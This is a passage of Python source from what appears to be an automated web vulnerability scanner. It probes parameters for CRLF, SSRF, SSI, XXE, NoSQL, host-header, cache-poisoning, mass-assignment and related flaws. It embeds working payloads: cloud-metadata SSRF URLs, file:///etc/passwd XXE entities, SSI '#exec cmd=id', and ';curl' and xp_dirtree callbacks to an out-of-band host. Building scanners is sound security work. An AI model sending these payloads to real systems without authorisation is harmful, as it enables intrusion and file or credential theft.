        if ip.kind not in self.HEAVY_KINDS + ("header", "cookie"):
            return []
        can = self._canary()
        hname = f"x-crlf-{can}"                       # unique, lowercase (httpx header keys are lower)
        hval = f"inj{can}"
        seps = ["%0d%0a", "%0a", "\r\n", "\n", "%0D%0A", "%250d%250a",
                "%25%30%64%25%30%61", "%E5%98%8A%E5%98%8D", "%u000d%u000a", "čĊ"]
        injections = [f"{s}{hname}: {hval}" for s in seps]
        injections += [f"{s}Set-Cookie: crlf{can}=1" for s in ("%0d%0a", "%0a", "\r\n")]
        for payload in injections:
            # Encode the single space in "name: value" so the request line is not mangled; keep the
            # pre-encoded CR/LF verbatim by splicing raw into the query (mutate would re-encode '%').
            safe = payload.replace(" ", "%20")
            if ip.kind == "query":
                req = self._raw_query_req(ip, _url.quote(str(ip.original), safe="") + safe)
            else:
                req = ip.mutate(str(ip.original) + payload, mode="replace")
            try:
                r = await self.client.send(req)
            except Exception:
                continue
            hdrs = r.headers or {}
            for k, v in hdrs.items():
                if k.lower() == hname and can in str(v):
                    return [WebFinding("crlf", "high", ip.base.url, ip.name,
                            f"CRLF HTTP response-header injection: payload {payload!r} made the server emit "
                            f"'{hname}: {str(v)[:40]}' (reflection-proof — present in the RESPONSE HEADERS).",
                            "crlf-header", 0.95, verified=True)]
            sc = hdrs.get("set-cookie", "") or hdrs.get("Set-Cookie", "")
            if f"crlf{can}=1" in str(sc):
                return [WebFinding("crlf", "high", ip.base.url, ip.name,
                        f"CRLF injection: attacker-controlled Set-Cookie injected via {payload!r} "
                        f"(session fixation / cache). Set-Cookie: {str(sc)[:60]}", "crlf-setcookie", 0.95, verified=True)]
        return []

    # -- SSRF (in-band metadata/internal/proto + blind/redirect OAST) --------
    # -- SSRF (in-band metadata/internal/proto + blind/redirect OAST) --------
    async def _ssrf_inband(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """Server-Side Request Forgery — maximally comprehensive, low-FP/low-FN. Confirms ONLY by
        evidence the payload itself can never contain: real cloud-metadata field signatures (or the
        metadata service's own 'missing required header' error), internal-service banners absent from
        the baseline, local-file contents via file://, or an out-of-band collaborator callback for the
        blind/redirect families. Every in-band signature is matched AFTER the injected URL (and its
        encodings) is stripped from the body (_ssrf_strip), so a plain reflection cannot raise a
        finding, and every signature must also be ABSENT from the baseline response."""
        if ip.kind not in ("query", "body"):
            return []
        orig = str(ip.original or "")
        urlish = ("://" in orig) or orig.startswith(("http", "//", "ftp", "file", "gopher", "dict"))
        if ip.name.lower() not in _SSRF_PARAMS and not urlish:
            return []
        base_text = base.text or ""

        async def _fetch(value: str):
            """Replace the insertion point with `value`; on a WAF block, retry the query spliced
            RAW with URL-encoded variants so a filtered scheme/host still reaches the fetcher."""
            r = await self.client.send(ip.mutate(value, mode="replace"))
            if not self._blocked(r):
                return r
            if ip.kind == "query":
                for enc in (_url.quote(value, safe=""), _url.quote_plus(value)):
                    r2 = await self.client.send(self._raw_query_req(ip, enc))
                    if not self._blocked(r2):
                        return r2
            return r

        # (1) in-band cloud metadata — AWS / GCP / Azure / Alibaba, each with IP-encoding bypasses.
        for provider, path, sig, host in _SSRF_META_TARGETS:
            reps = _ssrf_ip_reps(host) if re.match(r"^\d+\.\d+\.\d+\.\d+$", host) else [host]
            for rep in reps[:6]:
                target = f"http://{rep}{path}"
                r = await _fetch(target)
                if not r.status:
                    continue
                hay = _ssrf_strip(r.text or "", target, rep, host, path)
                # Require >= 2 DISTINCT metadata fields (a real metadata document returns many:
                # instance-id + ami-id + accountId + region + privateIp …). A single coincidental
                # token on a page is NOT enough — this matches the AI-loop tool's rigor and prevents a
                # one-word match (e.g. a page mentioning "instance-id") from becoming a phantom SSRF.
                new_fields = {x.lower() for x in sig.findall(hay)} - {x.lower() for x in sig.findall(base_text)}
                if len(new_fields) >= 2:
                    rep_note = "" if rep == host else f" (blocklist bypass via {rep!r})"
                    return [WebFinding("ssrf", "high", ip.base.url, ip.name,
                            f"SSRF confirmed: server fetched {provider} cloud-metadata at {target} and "
                            f"returned metadata-only content (fields: {sorted(new_fields)[:4]}){rep_note}.",
                            "metadata", 0.9, verified=True)]

        # (2) internal-service probing — 127.0.0.1 / [::1] on common back-end ports.
        for ihost, port in _SSRF_INTERNAL:
            target = f"http://{ihost}:{port}/"
            r = await _fetch(target)
            if not (r.status or (r.text or "")):
                continue
            hay = _ssrf_strip(r.text or "", target, ihost)
            m = _SSRF_BANNER.search(hay)
            if m and not _SSRF_BANNER.search(base_text):
                return [WebFinding("ssrf", "high", ip.base.url, ip.name,
                        f"SSRF confirmed: server reached internal service {target} — response carried a "
                        f"back-end service banner absent from the baseline ('{m.group(0)[:60]}').",
                        "internal-port", 0.8, verified=True)]

        # (3) protocol smuggling — file:// (local-file read), dict:// & gopher:// (service banners).
        for label, payload, sig in _SSRF_PROTO:
            r = await _fetch(payload)
            if not (r.status or (r.text or "")):
                continue
            hay = _ssrf_strip(r.text or "", payload)
            m = sig.search(hay)
            if m and not sig.search(base_text):
                sev = "critical" if label == "file" else "high"
                what = "local file contents" if label == "file" else "an internal-service banner"
                return [WebFinding("ssrf", sev, ip.base.url, ip.name,
                        f"SSRF via {label}:// — server dereferenced {payload} and returned {what} "
                        f"('{m.group(0)[:60]}').", f"{label}-scheme",
                        0.9 if label == "file" else 0.8, verified=True)]

        # (4) blind + redirect-based SSRF — out-of-band DNS/HTTP collaborator callback (correlated
        # later by correlate_oast()). Guarded on a real OOB adapter being wired.
        if self.oob and hasattr(self.oob, "new_payload"):
            try:
                token, cb = self.oob.new_payload()
                chost = cb.split("//", 1)[-1].rstrip("/")
                variants = [
                    cb,                                          # direct http(s) fetch of the callback
                    f"http://{chost}/",
                    f"https://{chost}/",
                    f"//{chost}/",                               # scheme-relative
                    f"http://{chost}@127.0.0.1/",                # userinfo-confusion parser split
                    f"http://127.0.0.1#@{chost}/",               # fragment-confusion parser split
                    f"{cb.rstrip('/')}/r?to=http://169.254.169.254/latest/meta-data/",  # redirect chain
                    f"gopher://{chost}/_",                       # forces an outbound DNS resolution
                ]
                for v in variants:
                    await self.client.send(ip.mutate(v, mode="replace"))
                self._oast_pending.append((token, WebFinding(
                    "ssrf", "high", ip.base.url, ip.name,
                    f"blind/redirect SSRF: server-side fetch of an out-of-band URL — collaborator "
                    f"callback (DNS/HTTP) expected on token {token}.", "oast-callback", 0.9, verified=True)))
            except Exception as e:
                logger.debug(f"[web_audit] SSRF OAST setup failed on {ip.name}: {e}")
        return []

    async def _ssi(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        if ip.kind not in self.HEAVY_KINDS:
            return []
        # Reflection-proof oracle: a COMPUTED value the literal payload NEVER contains. A plain
        # reflection — or template comment-stripping — echoes the operands back but can never produce
        # their SUM; only genuine server-side #exec of `expr` does. (The old echo-mark oracle fired on
        # ANY endpoint that merely reflects input, e.g. testasp's mined params — 16 phantom SSI.)
        a, b = 916337, 82609
        expected = str(a + b)                          # 998946 — unforgeable by reflection
        for payload, tech in ((f'<!--#exec cmd="expr {a} + {b}"-->', "ssi-exec-expr"),
                              (f'<!--#exec cmd="echo {a}+{b}|bc"-->', "ssi-exec-bc")):
            r = await self.client.send(ip.mutate(payload))
            body = r.text or ""
            if expected in body and str(a) not in body and str(b) not in body:
                return [WebFinding("ssi", "high", ip.base.url, ip.name,
                        f"SSI injection: an #exec directive was evaluated server-side "
                        f"(expr {a}+{b} returned {expected}).", tech, 0.9, verified=True)]
        # #exec cmd="id" -> command execution (RCE). uid=NN(name) gid=NN( is impossible to reflect,
        # and must be ABSENT from the baseline (a page already showing an id string can't FP).
        _ID_RE = re.compile(r'uid=\d+\([^)]+\)\s*gid=\d+\(')
        r = await self.client.send(ip.mutate('<!--#exec cmd="id"-->'))
        m = _ID_RE.search(r.text or "")
        if m and not _ID_RE.search(base.text or ""):
            return [WebFinding("ssi", "critical", ip.base.url, ip.name,
                    f"SSI -> command execution: #exec cmd=\"id\" returned {m.group(0)[:60]} "
                    f"(reflection-proof).", "ssi-exec-id", 0.95, verified=True)]
        return []

    # -- LDAP / XPath injection (error-based) --------------------------------
    async def _ldap_xpath(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        if ip.kind not in ("query", "body"):
            return []
        base_ldap = bool(_LDAP_ERRORS.search(base.text)) or bool(_XPATH_ERRORS.search(base.text))
        r = await self.client.send(ip.mutate(ip.original + "')(|(cn=*"))
        body = r.text or ""
        if _LDAP_ERRORS.search(body) and not base_ldap:
            return [WebFinding("ldap_injection", "high", ip.base.url, ip.name,
                    "LDAP injection: a filter error was triggered by the payload.", "error-based", 0.8, verified=True)]
        if _XPATH_ERRORS.search(body) and not base_ldap:
            return [WebFinding("xpath_injection", "high", ip.base.url, ip.name,
                    "XPath injection: an XPath error was triggered by the payload.", "error-based", 0.8, verified=True)]
        return []

    # -- HTTP Parameter Pollution -------------------------------------------
    async def _hpp(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """Add a DUPLICATE of this parameter with a canary value. If the canary surfaces in the
        response, the server merged/selected the injected copy -> HTTP parameter pollution (a
        filter-bypass / logic-abuse surface). Guarded against the canary already being on the page."""
        if ip.kind not in ("query", "body"):
            return []
        b = ip.base
        if ip.kind == "body" and b.content_type != "form":
            return []
        canary = "hpp" + self._canary() + "z"
        ctl = "hpc" + self._canary() + "z"
        ctl_name = "z" + self._canary()
        if canary in (base.text or "") or ctl in (base.text or ""):
            return []

        def _with(extra_name, extra_val):
            if ip.kind == "query":
                p = _url.urlparse(b.url)
                pairs = _url.parse_qsl(p.query, keep_blank_values=True) + [(extra_name, extra_val)]
                return Request(method=b.method, url=p._replace(query=_url.urlencode(pairs)).geturl(),
                               headers=dict(b.headers), body=b.body, content_type=b.content_type)
            pairs = _url.parse_qsl(b.body or "", keep_blank_values=True) + [(extra_name, extra_val)]
            return Request(method=b.method, url=b.url, headers=dict(b.headers),
                           body=_url.urlencode(pairs), content_type="form")

        # CONTROL: append a DIFFERENTLY-NAMED param the app doesn't use. If it reflects, the page
        # echoes the raw URI / all params (canonical link, debug/404 echo), so a reflected duplicate
        # is NOT evidence of pollution — suppress to kill the echo-page false positive.
        cresp = await self.client.send(_with(ctl_name, ctl))
        if cresp.status and ctl in (cresp.text or ""):
            return []
        # real probe: DUPLICATE this param with the canary.
        r = await self.client.send(_with(ip.name, canary))
        if r.status and canary in (r.text or ""):
            return [WebFinding("http_parameter_pollution", "medium", ip.base.url, ip.name,
                    f"HTTP parameter pollution: a duplicate {ip.name}={canary} was reflected while a "
                    "differently-named control param was not — the server merged/selected the injected "
                    "copy.", "duplicate-param", 0.6, verified=True)]
        return []

    # -- XML injection ------------------------------------------------------
    async def _xml_injection(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """Inject XML metacharacters. If the value lands in a server-side XML document, a
        structure-breaking payload yields an XML parser error; if it's reflected into an XML/HTML
        response, an injected element comes back UNESCAPED. Either confirms markup/XML injection."""
        if ip.kind not in self.HEAVY_KINDS:
            return []
        base_err = bool(_XML_ERRORS.search(base.text or ""))
        r = await self.client.send(ip.mutate(ip.original + "</foo>]]>><!--"))
        if r.status and _XML_ERRORS.search(r.text or "") and not base_err:
            return [WebFinding("xml_injection", "high", ip.base.url, ip.name,
                    "XML injection: metacharacters triggered an XML parser error — the value is "
                    "embedded in a server-side XML document.", "error-based", 0.8, verified=True)]
        tag = "axi" + self._canary()
        r2 = await self.client.send(ip.mutate(f"<{tag}>77</{tag}>"))
        r2ct = ""
        for k, v in (r2.headers or {}).items():
            if k.lower() == "content-type":
                r2ct = (v or "").lower()
        # Only meaningful in an XML response: in JSON/text/plain, '<' and '>' are ordinary chars
        # (false positive), and unescaped markup reflection in an HTML page is XSS's job (handled by
        # _xss with a proper context guard), not XML injection. So gate strictly on an XML content-type.
        if r2.status and "xml" in r2ct and f"<{tag}>77</{tag}>" in (r2.text or ""):
            return [WebFinding("xml_injection", "medium", ip.base.url, ip.name,
                    f"XML injection: an injected <{tag}> element was reflected UNESCAPED in an XML "
                    "response — the value is not entity-encoded.", "tag-reflection", 0.6, verified=True)]
        return []

    # -- email / SMTP header injection (OAST-blind) -------------------------
    async def _mail_header(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """For mail-context params, inject CRLF + a Bcc: to the OAST address. If the mailer honours
        the smuggled header, an out-of-band SMTP/HTTP callback proves email-header injection —
        confirmed ONLY by OAST (no false positive). Degrades to a no-op without an OAST server."""
        if ip.kind not in ("query", "body") or ip.name.lower() not in _MAIL_PARAMS:
            return []
        if not (self.oob and hasattr(self.oob, "new_payload")):
            return []
        try:
            token, cb = self.oob.new_payload()
            host = cb.split("//", 1)[-1].rstrip("/")
            await self.client.send(ip.mutate(ip.original + f"\r\nBcc: probe@{host}"))
            self._oast_pending.append((token, WebFinding(
                "mail_header_injection", "high", ip.base.url, ip.name,
                f"email/SMTP header injection: a CRLF-smuggled Bcc to the OAST address — callback "
                f"expected on token {token}.", "oast", 0.85, verified=True)))
        except Exception:
            pass
        return []

    # -- SSRF / blind via OAST ----------------------------------------------
    async def _oast(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        if not self.oob or not hasattr(self.oob, "new_payload") or ip.kind not in self.HEAVY_KINDS:
            return []
        try:
            token, cb = self.oob.new_payload()
        except Exception:
            return []
        # SSRF: full-URL replace;  blind-SQLi/cmdi: append callback-triggering payloads
        variants = [cb,
                    f"http://{cb.split('//', 1)[-1]}",
                    ip.original + f";curl {cb}",
                    ip.original + f"';exec master..xp_dirtree '//{cb.split('//',1)[-1]}/a'--"]
        for v in variants:
            await self.client.send(ip.mutate(v))
        # correlation happens later (collect all, check once) to avoid per-point sleeps
        self._oast_pending.append((token, WebFinding(
            "ssrf", "high", ip.base.url, ip.name,
            f"out-of-band callback expected on token {token} (SSRF/blind injection).",
            "oast", 0.9, verified=True)))
        return []

    # -- XXE (XML external entity) — in-band file read + blind OAST -----------
    async def _xxe(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """XXE — per-ENDPOINT (POST an XML body), run once per URL. MANY vectors: classic external
        entity + parameter-entity (naive-filter bypass) reading /etc/passwd and Windows win.ini,
        php://filter base64 source/secret disclosure (decoded from the body), and XInclude (works when
        the DOCTYPE is stripped) — each tried as application/xml AND text/xml; plus blind OOB (direct +
        parameter-entity) when a collaborator is wired. Every in-band hit must be ABSENT from the
        baseline, so a page that already shows passwd-like text can't become a false XXE."""
        import base64 as _b64
        key = ip.base.url.split("#")[0]
        if key in self._xxe_seen:
            return []
        self._xxe_seen.add(key)
        base_text = base.text or ""
        pw_in_base = bool(_XXE_FILE_RE.search(base_text))

        def _mkreq(body: str, ct: str) -> Request:
            return Request(method="POST", url=ip.base.url,
                           headers={**(ip.base.headers or {}), "Content-Type": ct}, body=body)

        def _b64_leak(body: str) -> str:
            for blob in re.findall(r'[A-Za-z0-9+/]{40,}={0,2}', body or ""):
                try:
                    d = _b64.b64decode(blob + "=" * (-len(blob) % 4)).decode("utf-8", "ignore")
                except Exception:
                    continue
                if _XXE_FILE_RE.search(d) or "<?php" in d or "<?=" in d:
                    return d
            return ""

        _WININI_RE = re.compile(r"\[extensions\]|\[fonts\]|\[mci extensions\]", re.I)
        file_vectors = [
            ('<?xml version="1.0"?><!DOCTYPE d [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><d>&xxe;</d>',
             _XXE_FILE_RE, "file:///etc/passwd"),
            ('<?xml version="1.0"?><!DOCTYPE d [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><d>&xxe;</d>',
             _WININI_RE, "win.ini"),
            ('<?xml version="1.0"?><!DOCTYPE d [<!ENTITY % p SYSTEM "file:///etc/passwd">'
             '<!ENTITY x "start%p;end">]><d>&x;</d>', _XXE_FILE_RE, "parameter-entity"),
            ('<?xml version="1.0"?><d xmlns:xi="http://www.w3.org/2001/XInclude">'
             '<xi:include parse="text" href="file:///etc/passwd"/></d>', _XXE_FILE_RE, "xinclude"),
        ]
        php_vec = ('<?xml version="1.0"?><!DOCTYPE d [<!ENTITY xxe SYSTEM '
                   '"php://filter/convert.base64-encode/resource=/etc/passwd">]><d>&xxe;</d>')
        for ct in ("application/xml", "text/xml"):
            for body, sig, label in file_vectors:
                r = await self.client.send(_mkreq(body, ct))
                if r.status and sig.search(r.text or "") and not sig.search(base_text):
                    return [WebFinding("xxe", "critical", ip.base.url, ip.name or "<xml-body>",
                            f"XXE ({label}, Content-Type {ct}): external-entity file read reflected in the "
                            f"response, absent from baseline.", f"xxe-{label}", 0.92, verified=True)]
            if not pw_in_base:
                r = await self.client.send(_mkreq(php_vec, ct))
                dec = _b64_leak(r.text or "") if r.status else ""
                if dec:
                    return [WebFinding("xxe", "critical", ip.base.url, ip.name or "<xml-body>",
                            f"XXE via php://filter base64 (Content-Type {ct}): decoded file contents disclosed "
                            f"({dec.strip().splitlines()[0][:70]!r}).", "xxe-php-filter", 0.92, verified=True)]
        if self.oob and hasattr(self.oob, "new_payload"):
            try:
                token, cb = self.oob.new_payload()
                host = cb.split("//", 1)[-1].rstrip("/")
                for blind in (
                    f'<?xml version="1.0"?><!DOCTYPE d [<!ENTITY xxe SYSTEM "http://{host}/x">]><d>&xxe;</d>',
                    f'<?xml version="1.0"?><!DOCTYPE d [<!ENTITY % p SYSTEM "http://{host}/e">%p;]><d>1</d>',
                ):
                    await self.client.send(_mkreq(blind, "application/xml"))
                self._oast_pending.append((token, WebFinding(
                    "xxe", "critical", ip.base.url, ip.name or "<xml-body>",
                    f"blind XXE: external-entity callback expected on token {token}.", "xxe-oast", 0.9, verified=True)))
            except Exception:
                pass
        return []

    # -- Host-header injection — reflection (redirect/body) + blind OAST ------
    async def _host_header(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """Resend the request with a poisoned Host / X-Forwarded-Host. If the canary lands in the
        redirect Location or the body, the app trusts the Host header (password-reset poisoning,
        web-cache poisoning, routing). Per-URL (headers are request-wide) — run once per URL."""
        key = ip.base.url.split("#")[0]
        if key in self._hosthdr_seen:
            return []
        self._hosthdr_seen.add(key)
        canary = f"evil{self._canary()}.example"
        for hdr in ("Host", "X-Forwarded-Host"):
            # DON'T follow redirects: the canary host does not resolve, so following it would error
            # (status 0) and discard the 302's Location — exactly where host poisoning shows up.
            r = await self.client.send(Request(
                method=ip.base.method, url=ip.base.url,
                headers={**(ip.base.headers or {}), hdr: canary},
                body=ip.base.body, content_type=ip.base.content_type),
                follow_redirects=False)
            low = {k.lower(): v for k, v in (r.headers or {}).items()}
            if canary in low.get("location", ""):
                return [WebFinding("host_header_injection", "high", ip.base.url, hdr,
                        f"Host-header injection: a poisoned {hdr}: {canary} was reflected into the "
                        f"redirect Location — password-reset / cache poisoning.", "redirect-reflection",
                        0.85, verified=True)]
            if canary in (r.text or ""):
                # body reflection is often a harmless self-referential canonical/og:url/base-href —
                # report it TENTATIVE (needs a real password-reset/cache-key sink to confirm).
                return [WebFinding("host_header_injection", "medium", ip.base.url, hdr,
                        f"Host-header injection (tentative): a poisoned {hdr}: {canary} was reflected "
                        f"into the response body — often a self-referential URL; confirm it reaches a "
                        f"password-reset link or a cache key.", "body-reflection", 0.5, verified=False)]
        if self.oob and hasattr(self.oob, "new_payload"):
            try:
                token, cb = self.oob.new_payload()
                host = cb.split("//", 1)[-1].rstrip("/")
                await self.client.send(Request(
                    method=ip.base.method, url=ip.base.url,
                    headers={**(ip.base.headers or {}), "X-Forwarded-Host": host},
                    body=ip.base.body, content_type=ip.base.content_type))
                self._oast_pending.append((token, WebFinding(
                    "host_header_injection", "high", ip.base.url, "X-Forwarded-Host",
                    f"blind host-header/routing callback expected on token {token}.",
                    "oast", 0.85, verified=True)))
            except Exception:
                pass
        return []

    # -- web cache poisoning (unkeyed header reflection) --------------------
    async def _cache_poison(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """Send an UNKEYED forwarding header (X-Forwarded-Host, X-Original-URL, …) carrying a canary.
        If it is reflected into the response AND a cache sits in front (X-Cache / CF-Cache-Status /
        Age), the poisoned value can be served to other users = web cache poisoning. Reflection with
        no cache indicator is reported lower (unkeyed-input reflection to confirm). Per-URL."""
        key = ip.base.url.split("#")[0]
        if key in self._cache_seen:
            return []
        self._cache_seen.add(key)
        canary = f"cp{self._canary()}.example"
        for hdr in _CACHE_HEADERS:
            r = await self.client.send(Request(
                method=ip.base.method, url=ip.base.url,
                headers={**(ip.base.headers or {}), hdr: canary},
                body=ip.base.body, content_type=ip.base.content_type))
            if not r.status or canary not in (r.text or "") or canary in (base.text or ""):
                continue
            low = {k.lower(): v for k, v in (r.headers or {}).items()}
            cached = any(k in low for k in ("x-cache", "cf-cache-status", "age", "x-cache-hits",
                                            "x-varnish", "fastly-debug-digest")) \
                or "public" in low.get("cache-control", "").lower()
            if cached:
                return [WebFinding("web_cache_poisoning", "high", ip.base.url, hdr,
                        f"web cache poisoning: unkeyed {hdr}: {canary} was reflected into a CACHEABLE "
                        f"response (cache headers present) — poisons the entry for other users.",
                        "unkeyed-header", 0.75, verified=True)]
            return [WebFinding("web_cache_poisoning", "medium", ip.base.url, hdr,
                    f"unkeyed {hdr}: {canary} was reflected into the response — if the cache keys on "
                    f"this header it is poisonable (no cache indicator seen here).", "unkeyed-header",
                    0.5, verified=False)]
        return []

    async def correlate_oast(self, wait_s: float = 4.0, budget_s: float = 12.0) -> list[WebFinding]:
        """Check the OAST server for all injected tokens (Collaborator pattern). Each check may be a
        network/SSH round-trip to the collaborator, so with many pending tokens and a slow OOB this
        loop can stall — bound it with a wall-clock budget so a slow collaborator degrades OAST
        coverage gracefully instead of hanging the whole scan (the deterministic findings are already
        computed by the time we get here)."""
        if not self._oast_pending or not self.oob or not hasattr(self.oob, "check"):
            return []
        import time as _time
        await asyncio.sleep(wait_s)
        hits = []
        deadline = _time.monotonic() + budget_s
        for token, finding in self._oast_pending:
            if _time.monotonic() > deadline:
                logger.warning("[web_audit] OAST correlation hit its %ss budget with %d tokens left "
                               "unchecked (slow collaborator) — returning what we have.", budget_s,
                               len(self._oast_pending) - len(hits))
                break
            try:
                if self.oob.check(token):
                    hits.append(finding)
            except Exception:
                pass
        return hits

    # -- NoSQL injection: error → boolean differential -----------------------
    async def _nosql(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """NoSQL (Mongo/Couch/…) injection via value mutation: a NoSQL parser error, or a
        boolean differential between an always-true and always-false operator injection."""
        if ip.kind not in self.HEAVY_KINDS or not base.status:
            return []
        base_has_err = bool(_NOSQL_ERRORS.search(base.text))
        base_sig = _volatile_stripped_len(base.text)
        # error-based: characters that break a NoSQL query/JSON operator context.
        for ch in ("'", '"', "\\", "{", "[", "');", '"}]'):
            r = await self.client.send(ip.mutate(ip.original + ch))
            if r.status and not base_has_err and _NOSQL_ERRORS.search(r.text) and not _SQL_ERRORS.search(r.text):
                m = _NOSQL_ERRORS.search(r.text)
                return [WebFinding("nosql_injection", "high", ip.base.url, ip.name,
                        f"error-based: appending {ch!r} produced a NoSQL/driver error: "
                        f"'{m.group(0)[:90]}'.", "nosql-error", 0.85, verified=True)]
        # boolean-based: string-context operator injection (works even with no error surfaced).
        if base_sig > 200:
            def _nb_hit(rt, rf):
                # both probes must be genuine — a 429/403/WAF page on EITHER side is block/rate-limit
                # noise, not operator logic (the same root cause as the SQLi phantom on brokencrystals).
                if not (rt.status and rf.status) or self._blocked(rt) or self._blocked(rf):
                    return False
                st, sf = _volatile_stripped_len(rt.text), _volatile_stripped_len(rf.text)
                return (rt.status == base.status and rf.status == base.status and _close(st, base_sig)
                        and not _close(st, sf) and abs(st - sf) > max(48, 0.03 * max(st, sf, 1)))
            # (true, false, CONFIRM-true, CONFIRM-false) — a differently-VALUED confirm pair (7/8) must
            # ALSO show the pattern, else the first diff is content-driven, not operator logic. This
            # kills the same phantom-injection FP the SQLi check had (the /manifest.json boolean NoSQL).
            for t_suf, f_suf, ct, cf in (
                    ("' || '1'=='1", "' || '1'=='2", "' || '7'=='7", "' || '7'=='8"),
                    ('" || "1"=="1', '" || "1"=="2', '" || "7"=="7', '" || "7"=="8'),
                    ("'||'1'=='1'||'", "'||'1'=='2'||'", "'||'7'=='7'||'", "'||'7'=='8'||'")):
                rt = await self.client.send(ip.mutate(ip.original + t_suf))
                rf = await self.client.send(ip.mutate(ip.original + f_suf))
                if not _nb_hit(rt, rf):
                    continue
                rct = await self.client.send(ip.mutate(ip.original + ct))
                rcf = await self.client.send(ip.mutate(ip.original + cf))
                if not _nb_hit(rct, rcf):
                    logger.debug(f"[web_audit] boolean NoSQL on {ip.name} NOT confirmed by 7/8 pair "
                                 f"— discarding as content-driven false positive")
                    continue
                st, sf = _volatile_stripped_len(rt.text), _volatile_stripped_len(rf.text)
                return [WebFinding("nosql_injection", "high", ip.base.url, ip.name,
                        f"boolean-diff: TRUE({t_suf})~baseline(sig={st}~{base_sig}) but "
                        f"FALSE({f_suf}) differs (sig={sf}), confirmed with a 2nd operator pair — "
                        f"NoSQL operator injection.", "nosql-boolean", 0.8, verified=True)]
        return []

    # -- CSRF: state-changing POST form with no anti-CSRF token --------------
    async def _csrf(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """A state-changing POST form that carries NO anti-CSRF token is CSRF-prone. Evaluated once
        per form; reported tentative (verified=False) unless the app also sets a session cookie
        without SameSite protection (which makes cross-site submission actually work)."""
        b = ip.base
        if b.method != "POST" or b.content_type != "form" or not b.body:
            return []
        key = (b.url, b.method)
        if key in self._csrf_seen:
            return []
        self._csrf_seen.add(key)
        # does ANY field on this form look like an anti-CSRF token?
        fields = [k for k, _ in _url.parse_qsl(b.body, keep_blank_values=True)]
        if any(_CSRF_TOKEN_FIELD.search(f or "") for f in fields):
            return []
        # a custom-header requirement (X-Requested-With / X-CSRF-*) also mitigates simple CSRF.
        if any(h.lower() in ("x-requested-with", "x-csrf-token", "x-xsrf-token") for h in (b.headers or {})):
            return []
        # SameSite hardening on the session cookie downgrades the risk from real to tentative.
        setck = (base.headers.get("Set-Cookie", "") if base.headers else "")
        cookie_was_set = bool(getattr(base, "chain_set_cookie", False)) or bool(setck)
        samesite_hardened = re.search(r"samesite\s*=\s*(strict|lax)", setck or "", re.I)
        if cookie_was_set and not samesite_hardened:
            return [WebFinding("csrf", "medium", b.url, ",".join(fields[:6]),
                    "state-changing POST form has no anti-CSRF token and the session cookie is set "
                    "without SameSite=Strict/Lax — cross-site forged submission is likely.",
                    "missing-csrf-token", 0.7, verified=False)]
        return [WebFinding("csrf", "low", b.url, ",".join(fields[:6]),
                "state-changing POST form has no visible anti-CSRF token field (confirm the session "
                "cookie's SameSite and any header/origin checks before exploiting).",
                "missing-csrf-token", 0.5, verified=False)]

    async def _mass_assign(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """API mass assignment (OWASP API3): ADD privileged fields the client shouldn't control
        (role/is_admin/isAdmin/…) to a JSON body. If the server accepts + reflects an injected
        privilege field that was absent from the baseline, it likely bound it into the object. An
        echo-API false positive is filtered by ALSO injecting a random control field: if that random
        field is reflected too, the app just echoes the body, so nothing is flagged. Once per request."""
        b = ip.base
        if b.content_type != "json" or ip.kind != "body" or not b.body:
            return []
        rk = (b.method, b.url.split("#")[0])
        if rk in self._massassign_seen:
            return []
        self._massassign_seen.add(rk)
        try:
            obj = json.loads(b.body)
        except Exception:
            return []
        if not isinstance(obj, dict):
            return []
        priv = {"role": "admin", "is_admin": True, "isAdmin": True, "admin": True, "is_staff": True,
                "is_superuser": True, "verified": True, "email_verified": True, "account_balance": 999999}
        inj = {k: v for k, v in priv.items() if k not in obj}
        if not inj:
            return []
        ctrl = "zz" + self._canary() + "zz"          # random field the app cannot know / bind
        body2 = dict(obj)
        body2.update(inj)
        body2[ctrl] = "c" + self._canary()
        resp = await self.client.send(Request(method=b.method, url=b.url, headers=dict(b.headers),
                                              body=json.dumps(body2), content_type="json"))
        if not resp.status:
            return []
        rt, bt = resp.text or "", base.text or ""
        if f'"{ctrl}"' in rt:                          # echo-API — it reflects everything, not binding
            return []
        for k in inj:
            needle = f'"{k}"'
            if needle in rt and needle not in bt:
                return [WebFinding("mass_assignment", "high", b.url, k,
                        f"mass assignment: an extra field {k!r} injected into the JSON body was accepted "
                        f"and reflected in the response while a random control field was NOT — the client "
                        f"can set a property it should not control (privilege/attribute escalation).",
                        "reflected-privileged-field", 0.7, verified=False)]
        return []

    async def _bola(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """BOLA/IDOR (OWASP API1) candidate: an object-id parameter whose ADJACENT values return a
        DIFFERENT but similarly-shaped 200 object — i.e. objects are walkable by changing the id.
        Numeric ids only (low FP), pagination/sizing params excluded, login/deny walls skipped.
        Tentative (verified=False): confirming a real authorization bypass needs a second identity."""
        if ip.kind not in ("path", "query"):
            return []
        name = (ip.name or "").lower()
        if name in _NON_ID_NUMERIC:
            return []
        val = (ip.original or "").strip()
        if not (val.isdigit() and (ip.kind == "path" or _ID_PARAM.search(name))):
            return []
        if not base.status or base.status >= 400:
            return []
        bsig = _volatile_stripped_len(base.text)
        if bsig < 120:                       # too small to be a meaningful object
            return []
        n = int(val)
        neighbors = [str(n + 1)] + ([str(n - 1)] if n >= 2 else [str(n + 2)])
        for nb in neighbors:
            r = await self.client.send(ip.mutate(nb))
            if not r.status or r.status >= 400:
                continue
            rtext = r.text or ""
            if (re.search(r"sign\s?in|log\s?in|please log|authentication required|not authoriz",
                          rtext, re.IGNORECASE) and "logout" not in (base.text or "").lower()):
                continue                     # adjacent id hit a login/deny wall — access denied, not BOLA
            nsig = _volatile_stripped_len(rtext)
            if nsig < 120:
                continue
            # If ONLY numbers differ (the page just echoes the id / has counters) it is NOT a distinct
            # object — require a real content difference beyond digits, of SIMILAR shape (len within 40%).
